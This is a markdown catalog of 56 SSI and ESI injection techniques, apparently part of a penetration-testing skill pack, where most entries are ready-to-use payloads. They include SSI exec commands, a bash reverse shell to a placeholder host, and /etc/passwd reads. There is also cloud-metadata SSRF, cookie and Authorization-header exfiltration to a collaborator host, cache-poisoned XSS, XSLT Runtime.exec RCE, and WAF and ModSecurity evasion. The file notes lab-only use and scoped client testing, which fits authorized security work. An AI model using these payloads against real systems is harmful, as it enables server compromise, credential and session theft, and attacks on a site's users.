# SSI / ESI Technique Catalog (50+)

The core of this skill. Each entry (`▸`) is a distinct technique with a payload/command and
when to use it. Grouped §A–§H. Foundation: Apache `mod_include` docs, W3C ESI 1.0, GoSecure's
"Edge Side Include Injection" research, HackTricks, PayloadsAllTheThings, vendor docs and CVEs.
Replace destructive/RCE actions with scoped PoCs in client work; use your own callback host.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 5 · §B 12 · §C 5 · §D 8 · §E 7 · §F 7 · §G 5 · §H 7 = **56**
> distinct techniques. Pick by tier + engine (`01`/`05`) and desired impact (`06`).

---

## §A — SSI detection & environment probes

**▸ A1. Benign parse confirm ★.** Proves the SSI parser ran with no side effect.
```
<!--#echo var="DATE_LOCAL"-->          <!--#echo var="DOCUMENT_NAME"-->
```
Interpreted → a date/filename appears; the comment vanishes from raw source. Reflected
literal → not SSI.

**▸ A2. Error-message confirm.** A malformed/failed directive triggers the SSI error string.
```
<!--#config errmsg="SSI-‹CANARY›"--><!--#include virtual="/does-not-exist-‹CANARY›"-->
```
Your canary error in the body = parser executed.

**▸ A3. `.shtml`/handler surface discovery.** Find where SSI is wired on.
```
# request same resource as .shtml/.shtm/.stm; look for server-parsed behavior
GET /page.shtml   GET /page.stm   GET /index.shtml
```
⚑ `XBitHack on` means a plain `.html` with the execute bit is SSI-live — don't assume by
extension alone.

**▸ A4. nginx SSI probe.** nginx subset (`include`/`echo`/`config`/`set`/`if`, **no exec**).
```
<!--# echo var="remote_addr" -->       <!--# block name="x" --><!--# endblock -->
```

**▸ A5. Variable-leak recon.** One directive, broad disclosure.
```
<!--#printenv-->
```

---

## §B — SSI exploitation directives

**▸ B1. `exec cmd` RCE ★ (lab-only).**
```
<!--#exec cmd="id"-->          <!--#exec cmd="uname -a"-->
```

**▸ B2. `exec cmd` reverse shell (lab-only).**
```
<!--#exec cmd="bash -c 'bash -i >& /dev/tcp/‹YOUR-HOST›/‹PORT› 0>&1'"-->
```

**▸ B3. `exec cgi` script invocation.** When `cmd` is disabled but CGI is reachable.
```
<!--#exec cgi="/cgi-bin/‹script›"-->
```

**▸ B4. `include virtual` file read / source disclosure ★.**
```
<!--#include virtual="/etc/passwd"-->
<!--#include virtual="/var/www/app/config.php"-->
```
⚑ Executable targets run, not display — pick static-served paths for source.

**▸ B5. `include file` traversal LFI.**
```
<!--#include file="../../../../etc/passwd"-->
```

**▸ B6. `include virtual` → CGI reach / internal SSRF.**
```
<!--#include virtual="/cgi-bin/stats.cgi?x=;id"-->       <!--#include virtual="/server-status"-->
```

**▸ B7. `echo var` info leak.**
```
<!--#echo var="HTTP_COOKIE"-->     <!--#echo var="SCRIPT_FILENAME"-->     <!--#echo var="PATH"-->
```

**▸ B8. `echo encoding="none"` → XSS ★.** Default is entity-safe; `none` is not.
```
<!--#echo var="HTTP_USER_AGENT" encoding="none"-->     (UA: <svg onload=alert(document.domain)>)
```

**▸ B9. `set` + `echo` payload staging.** Assemble a value filters would block whole.
```
<!--#set var="p" value="<svg/onload=alert(1)>"--><!--#echo var="p" encoding="none"-->
```

**▸ B10. `fsize`/`flastmod` existence oracle.** Boolean file presence for wordlists.
```
<!--#fsize file="backup.zip"-->        <!--#flastmod virtual="/admin/.htpasswd"-->
```

**▸ B11. `if expr` boolean/file-test oracle.** No-reflection channel; reads headers/env/FS.
```
<!--#if expr="-f '/etc/shadow'"-->Y<!--#else-->N<!--#endif-->
<!--#if expr="req('X-Debug')=='on'"-->debug<!--#endif-->
```

**▸ B12. `config errmsg` output control.** Shape errors to confirm or to smuggle a marker.
```
<!--#config errmsg="PWN-‹CANARY›"-->
```

---

## §C — ESI detection & engine fingerprint

**▸ C1. ESI comment interpretation probe ★.** Most engines process the inside; vanish = hit.
```
x<!--esi-->y        →  if ESI on, renders "xy" (the marker is consumed)
x<!--esi-->-->z     →  behaviors differ per engine (use to fingerprint)
```
Compare against a plain `<!-- -->` comment, which stays in source.

**▸ C2. `esi:remove` inverse probe.** Content inside shows **only when ESI is NOT processed**.
```
<esi:remove>ESI-OFF-‹CANARY›</esi:remove>
```
Marker gone → ESI processed. Marker present → not processed.

**▸ C3. `Surrogate-*` / infra-header fingerprint.** Read the plumbing (no payload).
```
# response: Surrogate-Control, X-Cache, Age, Via: ...(varnish|squid|ApacheTrafficServer),
#           X-Served-By/Fastly-*, X-Akamai-* → ESI surrogate likely in path
```

**▸ C4. `esi:vars` support probe.** Separates Varnish/Fastly/nodesi (no vars) from the rest.
```
<esi:vars>$(HTTP_USER_AGENT)</esi:vars>
```
Your UA appears → engine supports `vars` (Squid/Akamai/Oracle/ATS/NodeJS esi).

**▸ C5. Blind include callback probe ★.** The most reliable positive on silent surrogates.
```
<esi:include src="http://‹COLLAB›.oast.site/esi-probe"/>
```
A hit on your collaborator = ESI include is live (and you have SSRF).

---

## §D — ESI include → SSRF & content injection

**▸ D1. External `esi:include` SSRF ★.** Surrogate fetches your URL from the *edge* network.
```
<esi:include src="http://‹COLLAB›.oast.site/"/>
<esi:include src="http://169.254.169.254/latest/meta-data/"/>
```

**▸ D2. Internal-host include.** Reach origin-internal/admin services the edge can route to.
```
<esi:include src="http://internal.svc.local/admin"/>
<esi:include src="http://127.0.0.1:8080/"/>
```

**▸ D3. `alt` failover include.** Primary + fallback — robust fetch / probe two hosts.
```
<esi:include src="http://‹COLLAB›/a" alt="http://‹COLLAB›/b"/>
```
⚑ Apache Traffic Server does **not** support `alt`/`onerror` on include.

**▸ D4. `onerror="continue"` resilient SSRF.** Keep the page assembling when a fetch fails.
```
<esi:include src="http://‹COLLAB›/x" onerror="continue"/>
```

**▸ D5. `esi:try`/`attempt`/`except` guarded include.** Structured failover for noisy targets.
```
<esi:try><esi:attempt><esi:include src="http://‹COLLAB›/t"/></esi:attempt>
<esi:except>err</esi:except></esi:try>
```

**▸ D6. Host-allowlist bypass via open redirect ★.** Fastly/Varnish restrict `src` to allowed
backends — include an *allowed* host endpoint that 3xx-redirects to your target.
```
<esi:include src="https://allowed-backend/redirect?url=http://169.254.169.254/"/>
```

**▸ D7. Cloud-metadata SSRF.** Highest-value internal target from an edge node.
```
<esi:include src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"/>
<esi:include src="http://metadata.google.internal/computeMetadata/v1/"/>   (needs header; see D8)
```

**▸ D8. Oracle `request_header` host spoof — CVE-2019-2438.** Add headers to the include's
sub-request (e.g. a `Host`/metadata header) when the engine supports `request_header`.
```
<esi:include src="http://‹target›/"><esi:request_header name="Host" value="‹spoof›"/></esi:include>
```

---

## §E — ESI vars → XSS, cookie & header exfiltration

**▸ E1. `esi:vars` reflected XSS ★.** Query/headers substituted into the body *after* the app's
WAF ran — so classic XSS payloads land even when the app filters `<script>`.
```
<esi:vars>$(QUERY_STRING)</esi:vars>       (?x=<script>alert(document.domain)</script>)
<esi:vars>$(QUERY_STRING{x})</esi:vars>
```

**▸ E2. Cookie exfil via `$(HTTP_COOKIE)` in `src` ★.** Defeats `HttpOnly` — the surrogate
reads the cookie server-side and ships it to you in the include URL.
```
<esi:include src="http://‹COLLAB›/c?$(HTTP_COOKIE)"/>
```

**▸ E3. Cookie exfil via `$(HTTP_HEADER{Cookie})`.** Dictionary-header form (works where
`HTTP_COOKIE` is absent but header dict is supported).
```
<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>
<esi:include src="http://‹COLLAB›/c?$(HTTP_HEADER{Cookie})"/>
```
⚑ Apache Traffic Server cannot return `Cookie` via vars/header dict — no cookie theft there.

**▸ E4. Arbitrary request-header exfil.** Auth tokens, CSRF headers, internal headers.
```
<esi:include src="http://‹COLLAB›/h?ua=$(HTTP_USER_AGENT)&auth=$(HTTP_HEADER{Authorization})"/>
```

**▸ E5. ESI as XSS-filter / WAF bypass ★.** When the app blocks `<script>`/`onerror`, inject the
*ESI* tag; the surrogate emits the script, which the app never saw.
```
<esi:vars>%3Cscript%3Ealert(document.domain)%3C/script%3E</esi:vars>
<esi:include src="http://‹COLLAB›/x.html"/>      (fragment body is your XSS; reflected into page)
```

**▸ E6. Dictionary/sub-value substitution.** Pull one param/header cleanly into a sink.
```
<esi:vars>$(QUERY_STRING{redirect})</esi:vars>     <esi:vars>$(HTTP_HEADER{X-Api-Key})</esi:vars>
```

**▸ E7. Persisted (cached) XSS ★.** If the ESI-processed response is cached, your reflected XSS
is now served to **every** user of that cache key — reflected becomes stored. Chain with
`../web-cache` for key control. See `06`.

---

## §F — ESI inline / choose / assign / header manipulation / caching abuse

**▸ F1. `esi:inline` cache overwrite → mass hijack ★.** Define an inline fragment under the
name of a resource many pages include (e.g. a shared JS) → every consumer serves your content.
```
<esi:inline name="/assets/app.js" fetchable="no">alert(document.cookie)//</esi:inline>
```
⚑ Needs `inline` support (not Apache Traffic Server). This is the "overwrite `tempest.js`"
session-hijack pattern.

**▸ F2. `esi:choose`/`when`/`otherwise` conditional.** Logic + a boolean/env oracle.
```
<esi:choose><esi:when test="$(HTTP_COOKIE{sessionid})=='x'">A</esi:when>
<esi:otherwise>B</esi:otherwise></esi:choose>
```

**▸ F3. `esi:assign` + `esi:vars` (Akamai).** Store a header value, then emit/exfil it.
```
<esi:assign name="c" value="$(HTTP_COOKIE)"/><esi:include src="http://‹COLLAB›/?$(c)"/>
```

**▸ F4. `esi:eval` stored-fragment chaining.** Include *and process* a fragment's own ESI to
amplify or to execute ESI you planted elsewhere.
```
<esi:eval src="http://‹COLLAB›/frag-with-esi"/>
```

**▸ F5. `<!--esi-->` content smuggling / filter bypass.** Markup inside the ESI comment is
hidden from tools/WAFs that treat it as a comment but executed by the surrogate.
```
<!--esi <esi:include src="http://‹COLLAB›/"/> -->
```

**▸ F6. ESI response-header add/remove.** On engines that expose header ops (Oracle/ATS/vendor),
inject/suppress headers on the assembled response (e.g. drop CSP, add redirect).
```
<esi:include src="..."><esi:request_header name="X-Forwarded-For" value="127.0.0.1"/></esi:include>
```

**▸ F7. ESI cache-poisoning / deception chain.** Combine a cacheable ESI reflection with a
poisonable cache key (unkeyed header/param) so the surrogate stores and re-serves your
payload to others. Full chain in `../web-cache`; impact in `06`.

---

## §G — ESI + XSLT / XInclude → XXE, file read, RCE

Only on engines with `dca="xslt"` (Akamai ESI/ETS, Oracle Web Cache, some ATS builds).

**▸ G1. XSLT include transform ★.** Point the include at your XML + stylesheet.
```
<esi:include src="http://‹COLLAB›/data.xml" dca="xslt" stylesheet="http://‹COLLAB›/transform.xsl"/>
```

**▸ G2. XSLT → XXE file read.** Your stylesheet/XML declares an external entity.
```xml
<!-- transform.xsl / data.xml hosted on your box: -->
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
```
⚑ Many engines' XSLT libs (e.g. Xalan) don't resolve external **DTD** entities — prefer
`document()`/`unparsed-text()` in the stylesheet instead. See `../xxe` for parser-specific
entity tricks.

**▸ G3. XSLT `document()` SSRF/read.** Pull an internal URL or local file inside the transform.
```xml
<xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/>
<xsl:value-of select="unparsed-text('file:///etc/passwd')"/>
```

**▸ G4. XSLT extension-function RCE ★ (lab-only).** Xalan-J / processors with Java/EXSLT
extensions can instantiate classes → command execution.
```xml
<xsl:value-of select="rt:exec(rt:getRuntime(),'id')"
  xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"/>
```

**▸ G5. XInclude via ESI-fetched XML.** When the fetched fragment is parsed as XML with
XInclude enabled, pull files without a DTD.
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>
```

---

## §H — WAF / app-filter / mitigation bypass

**▸ H1. SSI directive whitespace/format tolerance.** `mod_include` tolerates spacing variants.
```
<!--#exec cmd="id"-->      <!--#exec    cmd = "id" -->      <!--#exec cmd='id'-->
```

**▸ H2. ESI tag casing / attribute splitting.** XML parsers are lenient; WAF regex often isn't.
```
<ESI:Include SRC="http://‹COLLAB›/"/>      <esi:include   src = "http://‹COLLAB›/" />
```

**▸ H3. Split-across-reflections (partial-tag) ★.** Two injectable params each hold half of the
directive; the page concatenates them into one valid tag the WAF never saw whole.
```
param1 = <esi:include src="http://‹COLLAB›/        param2 = "/>
param1 = <!--#exec cmd="                            param2 = id"-->
```

**▸ H4. CRLF / header-injection → force ESI ★.** Add `Surrogate-Control` so a surrogate starts
parsing an otherwise-ignored response.
```
...%0d%0aSurrogate-Control:%20content="ESI/1.0"
```

**▸ H5. Encode the payload past the app filter.** URL/entity-encode so the app stores it but the
downstream processor decodes & executes it.
```
%3C!--%23exec%20cmd=%22id%22--%3E          %3Cesi:include%20src=...%3E
<esi:vars>$(QUERY_STRING)</esi:vars>  with  ?x=%3Cscript%3E...  (decoded at substitution)
```

**▸ H6. Defeat Akamai `detect_injection`.** The guard strips attacker ESI; use engine-specific
variants (vendor tags, `<!--esi-->` wrapping, split tags H3) or target a different surrogate in
the chain that lacks the guard.

**▸ H7. OWASP CRS / ModSecurity ESI-rule evasion.** CRS flags `<esi:` and `<!--#`; evade with
casing (H2), splitting (H3), comment smuggling (F5/H1), or by moving the payload into a
reflected header the ruleset doesn't inspect for ESI.

---

## Choosing fast

- Which tier? → `01`/`05` fingerprint. SSI (origin) vs ESI (surrogate) decide §B vs §D–§G.
- SSI confirmed → §A to prove, §B for impact (exec/include first).
- ESI confirmed → §C to fingerprint the engine, then: SSRF §D · XSS/exfil §E · cache/inline §F ·
  XXE/RCE §G (XSLT engines only).
- Blocked by a filter/WAF → §H, then `05-detection-and-waf-bypass.md`.
- Want to turn a PoC into severity → `06-exploitation-and-impact.md`.
